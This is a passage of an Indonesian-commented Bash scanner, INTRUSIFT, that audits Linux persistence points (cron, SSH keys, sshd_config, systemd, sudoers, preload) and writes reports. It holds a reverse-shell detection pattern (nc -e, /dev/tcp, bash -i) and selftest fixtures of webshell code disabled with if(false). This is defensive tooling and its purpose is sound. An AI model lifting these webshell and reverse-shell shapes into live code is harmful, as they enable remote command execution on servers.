      [[ $snip =~ ^[[:space:]]*# ]] && continue
      add_finding MEDIUM persistence "$p" "$ln" CRON_REBOOT "$snip" \
        "Entri @reboot di cron — verifikasi pemilik dan perintahnya."
    done
  done
  okm "Cek cron selesai ($(pfile /etc/cron.d) dll.)"
}

persist_ssh() {
  hdr "Persistence: SSH authorized_keys"
  local d f
  while IFS= read -r -d '' f; do
    mapfile -t HITS < <(grep -H -n -a -E -- 'command=|no-pty|permitopen|environment=' -- "$f" 2>>"$ERRLOG")
    local h p ln snip rest
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      add_finding MEDIUM persistence "$p" "$ln" SSH_FORCED_CMD "$snip" \
        "authorized_keys dengan forced command — cek apakah dikenal (bisa sah utk git/rsync)."
    done
    local mt
    mt=$(stat -c '%y' "$f" 2>/dev/null | cut -d'.' -f1)
    add_finding INFO persistence "$f" 0 SSH_KEY_FILE "mtime: $mt" \
      "File authorized_keys (catat mtime; mtime aneh = dicurigai)."
  done < <(find "$(pfile /root/.ssh)" "$(pfile /home)"/*/\.ssh -maxdepth 1 -type f -name 'authorized_keys*' -print0 2>>"$ERRLOG")
  okm "Cek SSH keys selesai"
}

# Tracker nilai efektif sshd (kemunculan PERTAMA menang — sshd first-match)
EFF_PRL=""; EFF_PRL_SRC=""; EFF_PRL_LN=0; EFF_PRL_MATCH=0; SSHD_PORTS=""; MATCHBLK=0

_ssd_parse() {
  # _ssd_parse FILE DEPTH — parse sshd_config.
  # sshd: "Empty lines and lines starting with '#' are comments" (tanpa komentar
  # inline). Include diproses inline sesuai posisi (semantik sshd). Batasan:
  # blok Match hanya ditandai (kondisional), tidak dievaluasi per-koneksi.
  local f=$1 depth=$2 dir ln s kw rest val g gp
  [[ -f "$f" && $depth -le 2 ]] || return 0
  dir=${f%/*}
  ln=0
  while IFS= read -r s || [[ -n $s ]]; do
    (( ln++ ))
    [[ $s =~ ^[[:space:]]*$ || $s =~ ^[[:space:]]*# ]] && continue
    kw=${s%%[[:space:]]*}; rest=${s#"$kw"}; kw=${kw,,}
    case $kw in
      include)
        for g in $rest; do
          [[ $g != /* ]] && g="$dir/$g"
          [[ $SYSROOT != "/" && $g == /* ]] && g="${SYSROOT%/}$g"   # path absolut milik sysroot
          for gp in $g; do                   # expand glob pola include
            [[ -f $gp ]] && _ssd_parse "$gp" $((depth+1))
          done
        done ;;
      permitrootlogin)
        val=$rest; val=${val#"${val%%[![:space:]]*}"}; val=${val%%[[:space:]]*}; val=${val,,}
        local sev=LOW note
        [[ $val == yes ]] && sev=MEDIUM
        if [[ -n $EFF_PRL ]]; then
          note="PermitRootLogin tertulis tapi TIDAK EFEKTIF — nilai sudah ditentukan di $EFF_PRL_SRC:$EFF_PRL_LN (sshd first-match)."
        else
          EFF_PRL=$val; EFF_PRL_SRC=$f; EFF_PRL_LN=$ln; EFF_PRL_MATCH=$MATCHBLK
          note="PermitRootLogin tertulis — kemunculan pertama, sehingga ini nilai EFEKTIF (sshd first-match)."
        fi
        add_finding "$sev" persistence "$f" "$ln" SSHD_ROOT_LOGIN "$s" "$note" ;;
      permitemptypasswords)
        val=$rest; val=${val#"${val%%[![:space:]]*}"}; val=${val%%[[:space:]]*}; val=${val,,}
        [[ $val == yes ]] && add_finding MEDIUM persistence "$f" "$ln" SSHD_EMPTY_PASSWORDS "$s" \
          "PermitEmptyPasswords yes — akun tanpa password boleh login; nyaris selalu salah konfigurasi." ;;
      match)
        MATCHBLK=1 ;;   # direktif setelah Match bersifat kondisional s.d. Match berikutnya/EOF
      port)
        [[ $rest =~ [0-9]+ ]] && SSHD_PORTS+="${BASH_REMATCH[0]} " ;;
    esac
  done < "$f"
  return 0
}

_ssd_daemon_status() {
  # Keberadaan sshd_config ≠ daemon berjalan/listening. Proses/listen hanya
  # diperiksa pada sistem live (SYSROOT=/) — batasan didokumentasikan.
  if [[ "$SYSROOT" != "/" ]]; then
    add_finding INFO persistence "$(pfile /etc/ssh/sshd_config)" 0 SSHD_DAEMON "sysroot non-live" \
      "Batasan: status proses/listen sshd TIDAK diperiksa (SYSROOT=$SYSROOT bukan sistem live); hanya analisis config tertulis."
    return 0
  fi
  local running="tidak" listening="tidak" lports="" p out
  if command -v pgrep >/dev/null 2>&1 && pgrep -x sshd >/dev/null 2>&1; then running="ya"; fi
  if command -v ss >/dev/null 2>&1 || command -v netstat >/dev/null 2>&1; then
    out=$(ss -tln 2>/dev/null || netstat -tln 2>/dev/null || true)
    for p in 22 ${SSHD_PORTS:-}; do
      if printf '%s\n' "$out" | grep -qE "(^|[[:space:]])[0-9.:]+:$p([[:space:]]|$)"; then
        listening="ya"; lports+=" $p"
      fi
    done
  else
    lports=" (ss/netstat tidak tersedia)"
  fi
  add_finding INFO persistence "process" 0 SSHD_DAEMON "daemon=$running listening=$listening${lports:+ ports=$lports}" \
    "Status SSH daemon: config tertulis TIDAK berarti sshd berjalan/listening (dan sebaliknya, config bisa di-override run-time)."
}

persist_sshd() {
  hdr "Persistence: sshd_config (tertulis vs efektif)"
  local mainf; mainf="$(pfile /etc/ssh/sshd_config)"
  if [[ ! -f "$mainf" && ! -d "$(pfile /etc/ssh/sshd_config.d)" ]]; then
    log "  (tidak ada sshd_config — dilewati)"
    return 0
  fi
  EFF_PRL=""; EFF_PRL_SRC=""; EFF_PRL_LN=0; EFF_PRL_MATCH=0; SSHD_PORTS=""; MATCHBLK=0
  _ssd_parse "$mainf" 0
  local effnote="Nilai EFEKTIF PermitRootLogin = ${EFF_PRL:-<default OpenSSH: prohibit-password>} (kemunculan pertama — sshd first-match)."
  [[ -n $EFF_PRL && $EFF_PRL_MATCH -eq 1 ]] && effnote+=" Entri berada dalam blok Match (kondisional)."
  effnote+=" Batasan: parser first-match sederhana; Include dimodelkan inline; direktif per-koneksi tidak dievaluasi."
  if [[ -n $EFF_PRL ]]; then
    add_finding INFO persistence "$EFF_PRL_SRC" "$EFF_PRL_LN" SSHD_ROOT_EFFECTIVE \
      "PermitRootLogin efektif: $EFF_PRL" "$effnote"
  else
    add_finding INFO persistence "$mainf" 0 SSHD_ROOT_EFFECTIVE \
      "tidak ada PermitRootLogin aktif" "$effnote"
  fi
  _ssd_daemon_status
  okm "Cek sshd_config selesai"
}

persist_systemd() {
  hdr "Persistence: systemd / init / rc"
  local f
  # unit /etc: keyword hanya pada baris Exec*/Environment/OnCalendar (kurangi FP dari baris komentar)
  while IFS= read -r -d '' f; do
    mapfile -t HITS < <(awk -v pat="$PK_EXEC" 'tolower($0) ~ pat && $0 ~ /^[[:space:]]*(Exec|Environment|OnCalendar)/ {print FNR ":" $0}' "$f" 2>>"$ERRLOG")
    local h ln snip
    for h in "${HITS[@]}"; do
      ln=${h%%:*}; snip=${h#*:}
      add_finding HIGH persistence "$f" "$ln" SYSTEMD_SUSPICIOUS "$snip" \
        "Baris Exec*/Environment unit systemd memuat keyword mencurigakan — verifikasi apakah pekerjaan admin yang sah."
    done
    local mt
    mt=$(stat -c '%y' "$f" 2>/dev/null | cut -d'.' -f1)
    add_finding INFO persistence "${f}" 0 SYSTEMD_UNIT "mtime: $mt" \
      "Unit di /etc/systemd/system (triase: unit dikenal?)."
  done < <(find "$(pfile /etc/systemd/system)" -maxdepth 2 \( -name '*.service' -o -name '*.timer' \) -type f -print0 2>>"$ERRLOG")
  # /usr/lib/systemd/system: hanya cek baris Exec (tanpa listing, bisa ratusan)
  while IFS= read -r -d '' f; do
    mapfile -t HITS < <(awk -v pat="$PK_EXEC" 'tolower($0) ~ pat && $0 ~ /^[[:space:]]*Exec/ {print FNR ":" $0}' "$f" 2>>"$ERRLOG")
    local h2 ln2 snip2
    for h2 in "${HITS[@]}"; do
      ln2=${h2%%:*}; snip2=${h2#*:}
      add_finding HIGH persistence "$f" "$ln2" SYSTEMD_SUSPICIOUS "$snip2" \
        "Baris Exec unit systemd memuat keyword mencurigakan — verifikasi."
    done
  done < <(find "$(pfile /usr/lib/systemd/system)" -maxdepth 1 -name '*.service' -type f -size -2M -print0 2>>"$ERRLOG")
  # rc.local & init.d — hanya baris AKTIF (komentar diabaikan); init.d memakai
  # PK_INIT (tanpa /tmp//dev/shm) agar skrip init sah tidak jadi HIGH
  scan_persist_file RC_SUSPICIOUS - shell "$PK_EXEC" "$(pfile /etc/rc.local)" "$(pfile /etc/rc.d/rc.local)"
  while IFS= read -r -d '' f; do
    scan_persist_file INITD_SUSPICIOUS - shell "$PK_INIT" "$f"
  done < <(find "$(pfile /etc/init.d)" -maxdepth 1 -type f -print0 2>>"$ERRLOG")
  okm "Cek systemd/rc selesai"
}

_sudoers_scan_file() {
  # NOPASSWD pada baris AKTIF saja + konteks + permission file (mode 0440, root).
  local f=$1 ln s active tok note sev
  [[ -f $f && -r $f ]] || return 0
  ln=0
  while IFS= read -r s || [[ -n $s ]]; do
    (( ln++ ))
    active=$(sudoers_active "$s") || continue
    [[ ${active,,} == *nopasswd* ]] || continue
    tok=${active%%[[:space:]]*}
    sev=MEDIUM
    note="sudo NOPASSWD — konfigurasi yang PERLU DITINJAU, bukan otomatis malware. Verifikasi pemilik entri, host, dan command yang diizinkan."
    case $tok in
      '%sudo'|'%admin'|'%wheel'|'root')
        sev=LOW
        note="sudo NOPASSWD untuk '$tok' — pola bawaan umum distro (Debian/Ubuntu: %sudo). Tetap tinjau kebijakan; bukan indikasi malware." ;;
      'ALL')
        sev=HIGH
        note="sudo NOPASSWD untuk SEMUA pengguna (ALL) — nyaris selalu tidak sah; tinjau SEGERA." ;;
    esac
    add_finding "$sev" persistence "$f" "$ln" SUDOERS_NOPASSWD "$s" "$note"
  done < "$f"
  # permission: sudoers wajib mode 0440 milik root (visudo: 'bad permissions')
  local mode owner w
  mode=$(stat -c '%a' "$f" 2>>"$ERRLOG"); owner=$(stat -c '%u' "$f" 2>>"$ERRLOG")
  if [[ $mode =~ ^[0-7]{3,4}$ ]]; then
    w=${mode: -2}
    if (( (${w:0:1} & 2) || (${w:1:1} & 2) )); then
      add_finding HIGH persistence "$f" 0 SUDOERS_PERMS "mode=$mode (bisa ditulis non-root)" \
        "File sudoers bisa ditulis selain root — risiko eskalasi privilege. Rekomendasi admin: chmod 0440 '$f'."
    elif [[ ${mode: -3} != 440 ]]; then
      add_finding LOW persistence "$f" 0 SUDOERS_PERMS "mode=$mode" \
        "Permission sudoers bukan 0440 (visudo: 'bad permissions, should be mode 0440'). Rekomendasi: chmod 0440."
    fi
  fi
  if [[ $owner != 0 && -z "${INTRUSIFT_SELFTEST:-}" ]]; then
    # (selftest: fixture sysroot milik user uji, bukan sistem nyata — owner check
    #  tetap aktif pada pemakaian sungguhan, termasuk image mount)
    add_finding HIGH persistence "$f" 0 SUDOERS_PERMS "owner uid=$owner (bukan root)" \
      "File sudoers TIDAK dimiliki root — risiko manipulasi. Rekomendasi: chown root:root + chmod 0440."
  fi
  return 0
}

parse_visudo_output() {
  # parse output `visudo -c` (arg: TEXT [EXITCODE]):
  #   - 'parsed OK' dan 'bad permissions' diabaikan (permission sudah diperiksa
  #     sendiri via stat agar bekerja juga pada image/sysroot non-root)
  #   - syntax/parse error -> MEDIUM SUDOERS_SYNTAX
  #   - baris error lain ("unknown defaults entry" dst) saat EXITCODE != 0
  #     -> MEDIUM SUDOERS_SYNTAX (sudo 1.9+ tak selalu memakai kata 'syntax error')
  local ln f rc=${2:-0}
  while IFS= read -r ln; do
    [[ -z "$ln" ]] && continue
    [[ $ln == *'parsed OK'* || $ln == *'bad permissions'* ]] && continue
    if [[ $ln == *'syntax error'* || $ln == *'parse error'* ]]; then
      f=$(printf '%s' "$ln" | grep -oE '/[^ :]+' | head -1)
      [[ $f == /* ]] || f="$(pfile /etc/sudoers)"
      add_finding MEDIUM persistence "$f" 0 SUDOERS_SYNTAX "$ln" \
        "Syntax error di sudoers (visudo) — konfigurasi bisa gagal dimuat/terindikasi diubah. Perbaiki dengan visudo."
    elif [[ $ln == *'Permission denied'* || $ln == *'not owned'* ]]; then
      add_finding INFO persistence "process" 0 SUDOERS_SYNTAX "$ln" \
        "visudo tidak dapat memeriksa sebagian file — jalankan scanner sebagai root untuk validasi penuh."
    elif (( rc != 0 )); then
      f=$(printf '%s' "$ln" | grep -oE '/[^ :]+' | head -1)
      [[ $f == /* ]] || f="$(pfile /etc/sudoers)"
      add_finding MEDIUM persistence "$f" 0 SUDOERS_SYNTAX "$ln" \
        "visudo melaporkan masalah sudoers (exit=$rc) — konfigurasi perlu ditinjau/perbaiki dengan visudo."
    fi
  done <<< "$1"
  return 0
}

_sudoers_validate() {
  # Validasi syntax via visudo — HANYA sistem live dgn visudo tersedia.
  if [[ "$SYSROOT" == "/" ]] && command -v visudo >/dev/null 2>&1; then
    local _vout _vrc=0
    _vout=$(visudo -c 2>&1) || _vrc=$?
    parse_visudo_output "$_vout" "$_vrc"
  else
    add_finding INFO persistence "$(pfile /etc/sudoers)" 0 SUDOERS_SYNTAX "validasi visudo dilewati" \
      "Batasan: syntax-check sudoers via visudo hanya pada sistem live (SYSROOT=/) bila visudo tersedia. Permission tetap diperiksa via stat."
  fi
  return 0
}

persist_misc() {
  hdr "Persistence: preload, passwd, sudoers, tmp"
  # ld.so.preload — rootkit loader
  local lp; lp="$(pfile /etc/ld.so.preload)"
  if [[ -s "$lp" ]]; then
    while IFS= read -r ln; do
      [[ -n "$ln" ]] && add_finding CRITICAL persistence "$lp" 0 LD_PRELOAD "$ln" \
        "/etc/ld.so.preload berisi entri — indikasi kuat rootkit (library hijack)."
    done < "$lp"
  fi
  # uid 0 selain root
  local pw; pw="$(pfile /etc/passwd)"
  if [[ -f "$pw" ]]; then
    local bad
    bad=$(awk -F: '($3==0 && $1!="root"){print $1}' "$pw" 2>>"$ERRLOG")
    if [[ -n "$bad" ]]; then
      add_finding CRITICAL persistence "$pw" 0 PASSWD_UID0 "$bad" \
        "Akun selain root dengan UID 0 — jalur akses root tersembunyi."
    fi
  fi
  # sudoers: NOPASSWD pada baris AKTIF saja (komentar & #uid dibedakan),
  # konteks ditinjauan (bukan otomatis malware), permission, validasi syntax.
  local sf
  while IFS= read -r -d '' sf; do
    _sudoers_scan_file "$sf"
  done < <(find "$(pfile /etc/sudoers.d)" -maxdepth 1 -type f -print0 2>>"$ERRLOG" ; printf '%s\0' "$(pfile /etc/sudoers)")
  _sudoers_validate
  # file executable/skrip di tmp
  local d f cnt=0
  for d in /tmp /var/tmp /dev/shm; do
    while IFS= read -r -d '' f; do
      (( cnt >= 100 )) && break 2
      add_finding HIGH persistence "$f" 0 TMP_EXEC "exec/script di $d" \
        "File executable/skrip di direktori temporary — lokasi favorit malware."
      cnt=$((cnt+1))
    done < <(find "$(pfile "$d")" -maxdepth 2 -type f \( -perm -u+x -o -name '*.sh' -o -name '*.py' -o -name '*.pl' -o -name '*.php' \) -print0 2>>"$ERRLOG")
  done
  okm "Cek preload/passwd/sudoers/tmp selesai"
}

check_processes() {
  (( DO_PROC )) || return 0
  [[ "$SYSROOT" == "/" ]] || return 0
  hdr "Proses live (reverse shell / tunnel)"
  command -v ps >/dev/null 2>&1 || { warn "ps tidak tersedia"; return 0; }
  local hits
  hits=$(ps -eo args= 2>/dev/null | grep -E '(n[c] +-.*[e]|/dev/tc[p]/|bash +-i +>&|python[0-9]? +-c +.*socket|socat +-|perl +-e +.*socket)' | grep -v 'grep -E' || true)
  if [[ -n "$hits" ]]; then
    while IFS= read -r ln; do
      add_finding CRITICAL persistence "process" 0 PROC_REVSHELL "$ln" \
        "Proses berpola reverse shell/tunnel — verifikasi PID dan parent-nya (ps -ef --forest)."
    done <<< "$hits"
  else
    okm "Tidak ada pola proses mencurigakan"
  fi
  return 0
}

run_persistence() {
  persist_cron
  persist_ssh
  persist_sshd
  persist_systemd
  persist_misc
  check_processes
  return 0
}

# ----------------------------------------------------------------------------
# Penulis output: TXT / JSON / CSV / HTML
# ----------------------------------------------------------------------------
write_txt() {
  local host now i
  host=$(hostname 2>/dev/null || echo 'unknown')
  now=$(date '+%Y-%m-%d %H:%M:%S %z')
  {
    printf '================================================================\n'
    printf ' LAPORAN INTRUSIFT v%s — Linux Threat Detection & Digital Forensics\n' "$VERSION"
    printf '================================================================\n'
    printf ' Host          : %s\n' "$host"
    printf ' Waktu scan    : %s\n' "$now"
    printf ' Webroot       : %s\n' "${WEBROOTS[*]}"
    printf ' Sysroot       : %s\n' "$SYSROOT"
    printf ' File kandidat : %s\n' "${FILES_TOTAL:-0}"
    printf '%s\n' '---------------------------------------------------------------'
    printf ' RINGKASAN: CRITICAL=%d HIGH=%d MEDIUM=%d LOW=%d INFO=%d (total %d)\n' \
      "$N_CRIT" "$N_HIGH" "$N_MED" "$N_LOW" "$N_INFO" "$TOTAL_FINDINGS"
    (( CAPPED )) && printf ' (batas temuan %d tercapai — hasil dipangkas, jalankan scan terarah)\n' "$MAX_FINDINGS"
    printf '================================================================\n\n'

    local sev
    for sev in "${SEV_ORDER[@]}"; do
      local n; n=$(sev_count "$sev")
      (( n == 0 )) && continue
      printf '%s\n' '---------------------------------------------------------------'
      printf '[%s] %d temuan\n' "$sev" "$n"
      printf '%s\n' '---------------------------------------------------------------'
      for i in "${!F_SEV[@]}"; do
        [[ "${F_SEV[$i]}" == "$sev" ]] || continue
        printf '\n  %s  %s:%s  [aturan: %s | kategori: %s]\n' "$sev" "${F_FILE[$i]}" "${F_LINE[$i]}" "${F_RULE[$i]}" "${F_CAT[$i]}"
        [[ -n "${F_SNIP[$i]}" ]] && printf '    cuplikan : %s\n' "${F_SNIP[$i]}"
        printf '    arti    : %s\n' "${F_NOTE[$i]}"
      done
      printf '\n'
    done

    if (( TOTAL_FINDINGS == 0 )); then
      printf 'Tidak ada temuan. Tetap lakukan pemeriksaan berkala.\n\n'
    fi

    printf '================================================================\n'
    printf ' BATASAN PEMERIKSAAN\n'
    printf '================================================================\n'
    printf ' - Persistence: hanya baris AKTIF yang dinilai; komentar (#) di cron,\n'
    printf '   sudoers, rc.local/init.d, dan sshd_config tidak dilaporkan.\n'
    printf '   Temuan NOPASSWD / URL berarti PERLU DITINJAU, bukan otomatis malware.\n'
    printf ' - SSH: analisis tertulis-vs-efektif adalah approximasi first-match\n'
    printf '   (sshd) + Include inline; blok Match tidak dievaluasi per-koneksi.\n'
    printf '   Status daemon/listening hanya diperiksa saat SYSROOT=/ (live).\n'
    printf ' - Sudoers: permission diperiksa via stat (berlaku juga di image mount);\n'
    printf '   validasi syntax via visudo hanya saat SYSROOT=/ dgn visudo tersedia.\n'
    printf ' - Scanner ini hanya membaca; tidak mengubah konfigurasi sistem target.\n'
    printf '================================================================\n'

    printf '================================================================\n'
    printf ' LANGKAH TRIASE CEPAT\n'
    printf '================================================================\n'
    printf ' 1. Mulai dari temuan CRITICAL (input HTTP -> eval/exec/write).\n'
    printf ' 2. Cek mtime:  stat FILE      — bandingkan dgn tanggal deploy.\n'
    printf ' 3. Isolasi: berhentikan webserver / blok file via .htaccess atau nginx deny.\n'
    printf ' 4. Cari proses:  ps -ef --forest ; lsof +D /var/tmp\n'
    printf ' 5. Bandingkan dengan deployment bersih (git diff / backup) sebelum menghapus.\n'
    printf ' 6. Rotasi kredensial (DB, wp-admin, SSH) — asumsikan sudah bocor.\n'
    printf ' 7. Simpan bukti dulu (copy + sha256sum) sebelum membersihkan.\n'
    printf '================================================================\n'
  } > "$OUT_TXT"
  return 0
}

write_csv() {
  local i
  printf 'severity,category,file,line,rule,snippet,note\n' > "$OUT_CSV"
  for sev in "${SEV_ORDER[@]}"; do
    for i in "${!F_SEV[@]}"; do
      [[ "${F_SEV[$i]}" == "$sev" ]] || continue
      printf '%s,%s,%s,%s,%s,%s,%s\n' \
        "$sev" "$(csv_esc "${F_CAT[$i]}")" "$(csv_esc "${F_FILE[$i]}")" \
        "${F_LINE[$i]}" "$(csv_esc "${F_RULE[$i]}")" "$(csv_esc "${F_SNIP[$i]}")" \
        "$(csv_esc "${F_NOTE[$i]}")" >> "$OUT_CSV"
    done
  done
  return 0
}

write_json() {
  local host now i
  host=$(hostname 2>/dev/null || echo 'unknown')
  now=$(date '+%Y-%m-%dT%H:%M:%S%z')
  {
    printf '{\n'
    printf '  "tool": "intrusift",\n  "version": "%s",\n' "$VERSION"
    printf '  "generated": "%s",\n  "host": "%s",\n' "$now" "$(json_esc "$host")"
    printf '  "sysroot": "%s",\n' "$(json_esc "$SYSROOT")"
    printf '  "webroots": ['
    for i in "${!WEBROOTS[@]}"; do
      (( i > 0 )) && printf ', '
      printf '"%s"' "$(json_esc "${WEBROOTS[$i]}")"
    done
    printf '],\n'
    printf '  "files_scanned": %s,\n' "${FILES_TOTAL:-0}"
    printf '  "summary": {"CRITICAL": %d, "HIGH": %d, "MEDIUM": %d, "LOW": %d, "INFO": %d, "total": %d, "capped": %s},\n' \
      "$N_CRIT" "$N_HIGH" "$N_MED" "$N_LOW" "$N_INFO" "$TOTAL_FINDINGS" "$CAPPED"
    printf '  "findings": ['
    local first=1 sev
    for sev in "${SEV_ORDER[@]}"; do
      for i in "${!F_SEV[@]}"; do
        [[ "${F_SEV[$i]}" == "$sev" ]] || continue
        (( first )) || printf ','
        first=0
        printf '\n    {"severity": "%s", "category": "%s", "file": "%s", "line": %s, "rule": "%s", "snippet": "%s", "note": "%s"}' \
          "$sev" "$(json_esc "${F_CAT[$i]}")" "$(json_esc "${F_FILE[$i]}")" "${F_LINE[$i]}" \
          "$(json_esc "${F_RULE[$i]}")" "$(json_esc "${F_SNIP[$i]}")" "$(json_esc "${F_NOTE[$i]}")"
      done
    done
    printf '\n  ]\n}\n'
  } > "$OUT_JSON"
  return 0
}

write_html() {
  local host now i sev n cls
  host=$(hostname 2>/dev/null || echo 'unknown')
  now=$(date '+%Y-%m-%d %H:%M:%S %z')
  {
    printf '<!DOCTYPE html>\n<html lang="id">\n<head>\n<meta charset="utf-8">\n'
    printf '<meta name="viewport" content="width=device-width, initial-scale=1">\n'
    printf '<title>Laporan INTRUSIFT</title>\n<style>\n'
    printf 'body{font-family:system-ui,sans-serif;margin:0;padding:1rem;background:#0f172a;color:#e2e8f0}\n'
    printf 'main{max-width:60rem;margin:0 auto}\n'
    printf 'h1{font-size:clamp(1.3rem,4vw,2rem)}\n'
    printf '.cards{display:flex;flex-wrap:wrap;gap:.5rem;margin:1rem 0}\n'
    printf '.card{padding:.75rem 1rem;border-radius:.5rem;background:#1e293b;min-width:8rem;flex:1}\n'
    printf '.card b{display:block;font-size:1.6rem}\n'
    printf '.crit b{color:#f87171}.high b{color:#fb923c}.med b{color:#fbbf24}.low b{color:#94a3b8}.info b{color:#60a5fa}\n'
    printf '.tblwrap{overflow-x:auto}\ntable{border-collapse:collapse;width:100%%;font-size:.85rem}\n'
    printf 'th,td{text-align:left;padding:.45rem .6rem;border-bottom:1px solid #334155;white-space:normal}\n'
    printf 'th{background:#1e293b;position:sticky;top:0}\n'
    printf 'td.code{font-family:ui-monospace,monospace;max-width:22rem;overflow-wrap:anywhere;color:#a5b4fc}\n'
    printf '.sev{padding:.15rem .5rem;border-radius:.3rem;font-weight:700;font-size:.75rem}\n'
    printf '.s-CRITICAL{background:#7f1d1d}.s-HIGH{background:#7c2d12}.s-MEDIUM{background:#78350f}.s-LOW{background:#334155}.s-INFO{background:#1e3a8a}\n'
    printf '.meta{color:#94a3b8;font-size:.85rem}\n@media(max-width:640px){td,th{padding:.35rem .3rem}}\n'
    printf '</style>\n</head>\n<body>\n<main>\n'
    printf '<h1>Laporan INTRUSIFT v%s</h1>\n' "$VERSION"
    printf '<p class="meta">Host %s &middot; %s &middot; webroot: %s &middot; sysroot: %s &middot; file kandidat: %s</p>\n' \
      "$(html_esc "$host")" "$(html_esc "$now")" "$(html_esc "${WEBROOTS[*]}")" "$(html_esc "$SYSROOT")" "${FILES_TOTAL:-0}"
    printf '<div class="cards">\n'
    for sev in "${SEV_ORDER[@]}"; do
      n=$(sev_count "$sev")
      case "$sev" in CRITICAL) cls=crit;; HIGH) cls=high;; MEDIUM) cls=med;; LOW) cls=low;; *) cls=info;; esac
      printf '<div class="card %s"><span>%s</span><b>%d</b></div>\n' "$cls" "$sev" "$n"
    done
    printf '</div>\n<div class="tblwrap"><table>\n<tr><th>Severity</th><th>File</th><th>Baris</th><th>Aturan</th><th>Cuplikan / Arti</th></tr>\n'
    for sev in "${SEV_ORDER[@]}"; do
      for i in "${!F_SEV[@]}"; do
        [[ "${F_SEV[$i]}" == "$sev" ]] || continue
        printf '<tr><td><span class="sev s-%s">%s</span></td><td class="code">%s:%s</td><td>%s</td><td class="code">%s</td><td>%s%s</td></tr>\n' \
          "$sev" "$sev" "$(html_esc "${F_FILE[$i]}")" "${F_LINE[$i]}" \
          "$(html_esc "${F_CAT[$i]}")" "$(html_esc "${F_RULE[$i]}")" \
          "$(html_esc "${F_SNIP[$i]}")" "$([[ -n "${F_NOTE[$i]}" ]] && printf '<br><small>%s</small>' "$(html_esc "${F_NOTE[$i]}")")"
      done
    done
    (( TOTAL_FINDINGS == 0 )) && printf '<tr><td colspan="5">Tidak ada temuan.</td></tr>\n'
    printf '</table></div>\n</main>\n</body>\n</html>\n'
  } > "$OUT_HTML"
  return 0
}

# ----------------------------------------------------------------------------
# Verifikasi inventaris aturan: setiap ID yang di-emit kode (add_finding /
# scan_persist_file) wajib tercantum di daftar --list-rules (RULE_* atau NS_*),
# dan sebaliknya setiap ID non-signature di daftar wajib dirujuk kode.
# Mencegah klaim "aturan tidak ada hanya karena tidak masuk daftar".
# ----------------------------------------------------------------------------
verify_rule_registry() {
  load_rules
  load_nonsig_rules
  local src=${BASH_SOURCE[0]}
  local toks id
  toks=$( { grep -vE '^[[:space:]]*#' "$src" | grep -oE 'add_finding( [^[:space:]]+){5}' | awk '{print $6}';
            grep -vE '^[[:space:]]*#' "$src" | grep -oE 'scan_persist_file [^[:space:]]+' | awk '{print $2}'; } \
          | sort -u | grep -E '^[A-Z][A-Z_0-9]+$' || true)
  local -A KNOWN=()
  for id in "${RULE_ID[@]}" "${NS_ID[@]}"; do KNOWN[$id]=1; done
  local bad=()
  while IFS= read -r id; do
    [[ -z "$id" ]] && continue
    [[ -n "${KNOWN[$id]:-}" ]] || bad+=("$id")
  done <<< "$toks"
  if (( ${#bad[@]} > 0 )); then
    errm "ID dipakai kode tapi TIDAK ada di inventaris --list-rules: ${bad[*]}"
    return 1
  fi
  # (tanda "" di bawah mencegah baris ini sendiri cocok dgn marker sed)
  local stripped; stripped=$(sed "/NSRULES-""BEGIN/,/NSRULES-""END/d" "$src")
  for id in "${NS_ID[@]}"; do
    grep -q -- "$id" <<< "$stripped" || { errm "ID $id ada di inventaris tapi tidak dirujuk kode"; return 1; }
  done
  okm "Inventaris aturan konsisten dgn kode (${#RULE_ID[@]} signature + ${#NS_ID[@]} non-signature)"
  return 0
}

# ----------------------------------------------------------------------------
# Selftest: fixture inert (if(false)) + sysroot palsu, verifikasi deteksi
# ----------------------------------------------------------------------------
selftest() {
  local t
  t=$(mktemp -d /tmp/intrusift-selftest.XXXXXX) || { errm "mktemp gagal"; return 2; }
  trap 'rm -rf "$t"' EXIT
  mkdir -p "$t/web/uploads" "$t/sys/etc/cron.d" "$t/sys/etc/systemd/system" \
           "$t/sys/root/.ssh" "$t/sys/dev/shm" "$t/sys/tmp" "$t/sys/etc/sudoers.d" \
           "$t/sys/home/u/.ssh" "$t/out/.work" \
           "$t/sys/etc/cron.daily" "$t/sys/etc/cron.weekly" "$t/sys/etc/ssh/sshd_config.d"

  cat > "$t/web/clean_index.php" <<'EOF'
<?php
// halaman normal (fixture bersih)
$page = $_GET['page'] ?? 'home';
echo htmlspecialchars($page);
$data = base64_decode($b64chunk);
mail('admin@example.invalid', 'form', $msg);
EOF
  cat > "$t/web/shell_eval.php" <<'EOF'
<?php
/* FIXTURE UJI — NON-FUNGSIONAL (if(false)) */
if (false) {
    eval($_POST['cmd']);
}
EOF
  local b64
  b64=$(printf 'A%.0s' $(seq 1 320))
  { printf '<?php\n/* FIXTURE UJI — NON-FUNGSIONAL */\nif (false) { $p = "%s"; echo eval(gzinflate(base64_decode($p))); }\n' "$b64"; } > "$t/web/shell_chain.php"
  cat > "$t/web/shell_wso.php" <<'EOF'
<?php
/* WSO 2.5.1 FIXTURE UJI — NON-FUNGSIONAL */
if (false) { system($_GET['c']); }
EOF
  cat > "$t/web/uploads/avatar.php" <<'EOF'
<?php
/* FIXTURE UJI uploader — NON-FUNGSIONAL */
if (false) { move_uploaded_file($_FILES['f']['tmp_name'], $_POST['p']); }
EOF
  cat > "$t/web/.cache.php" <<'EOF'
<?php
/* FIXTURE UJI dotfile — NON-FUNGSIONAL */
if (false) { echo shell_exec($_GET['x']); }
EOF
  cat > "$t/web/image.php.jpg" <<'EOF'
GIF89a
<?php /* FIXTURE UJI — NON-FUNGSIONAL */ if (false) { system($_GET['c']); }
EOF
  cat > "$t/web/page.jsp" <<'EOF'
<%-- FIXTURE UJI --%>
<% if (false) { Runtime.getRuntime().exec(request.getParameter("cmd")); } %>
EOF
  cat > "$t/web/page.aspx" <<'EOF'
<%@ Page Language="C#" %>
<% if (false) { /* FIXTURE UJI */ eval(Request["z0"]); } %>
EOF
  cat > "$t/web/shell_hex.php" <<'EOF'
<?php
/* FIXTURE UJI hex-eval — NON-FUNGSIONAL */
if (false) { $x = "\x65\x76\x61\x6c\x28\x24\x5f"; }
EOF
  cat > "$t/web/shell_backtick.php" <<'EOF'
<?php
/* FIXTURE UJI backtick — NON-FUNGSIONAL */
if (false) { $o = `$_GET['c']`; }
EOF
  cat > "$t/web/shell_multi.php" <<'EOF'
<?php
/* FIXTURE UJI multiline — NON-FUNGSIONAL */
if (false) {
    eval(
        $_POST['payload']
    );
}
EOF
